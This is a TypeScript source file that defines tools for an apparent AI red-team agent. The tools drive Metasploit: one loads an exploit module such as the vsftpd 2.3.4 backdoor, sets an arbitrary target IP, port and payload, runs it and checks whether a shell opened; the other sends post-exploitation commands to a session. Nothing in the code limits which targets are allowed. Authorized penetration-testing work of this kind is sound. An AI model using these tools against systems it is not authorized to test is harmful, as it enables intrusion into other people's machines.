import { FunctionTool } from '@google/adk'
import { z } from 'zod/v4'
import { msfStart, msfRun, msfClose } from '../../shared/kes-client.js'
import { createLogger } from '../../shared/logger.js'

const logger = createLogger('red_team_agent')

export const runExploitTool = new FunctionTool({
  name: 'run_exploit',
  description: 'Run a complete Metasploit exploit sequence. Manages session lifecycle automatically.',
  parameters: z.object({
    module: z.string().describe("Full module path e.g. 'exploit/unix/ftp/vsftpd_234_backdoor'"),
    target: z.string().describe('Target IP address'),
    port: z.number().describe('Target port'),
    payload: z.string().optional().describe("Optional payload e.g. 'cmd/unix/interact'"),
    options: z.record(z.string(), z.string()).optional().describe('Additional module options as key-value map'),
  }),
  execute: async ({ module, target, port, payload, options }) => {
    const start = Date.now()
    const sessionId = await msfStart()

    try {
      const commands = [
        `use ${module}`,
        `set RHOSTS ${target}`,
        `set RPORT ${port}`,
        ...(payload ? [`set PAYLOAD ${payload}`] : []),
        ...Object.entries(options ?? {}).map(([k, v]) => `set ${k} ${v}`),
        'set VERBOSE true',
        'run -j',
      ]

      let allOutput = ''
      for (const cmd of commands) {
        const result = await msfRun(sessionId, cmd)
        allOutput += `\n[CMD: ${cmd}]\n${result.output}`
        if (!result.success) break
      }

      const sessionOpened =
        allOutput.includes('Command shell session') ||
        allOutput.includes('Meterpreter session') ||
        allOutput.includes('uid=') ||
        allOutput.includes('Session')

      await logger.audit('run_exploit', { module, target, port }, { sessionOpened, outputLength: allOutput.length }, Date.now() - start)

      return { success: true, sessionOpened, output: allOutput, sessionId }
    } finally {
      await msfClose(sessionId)
    }
  },
})

export const runMsfCommandTool = new FunctionTool({
  name: 'run_msf_command',
  description: 'Send a single command to a persistent msfconsole session for interactive post-exploitation.',
  parameters: z.object({
    sessionId: z.string().describe('MSF session ID from run_exploit'),
    command: z.string().describe('MSF command to execute'),
    waitForPrompt: z.string().optional().describe("Override expected prompt e.g. 'meterpreter >'"),
  }),
  execute: async ({ sessionId, command, waitForPrompt }) => {
    const result = await msfRun(sessionId, command, waitForPrompt)
    return { output: result.output, success: result.success }
  },
})
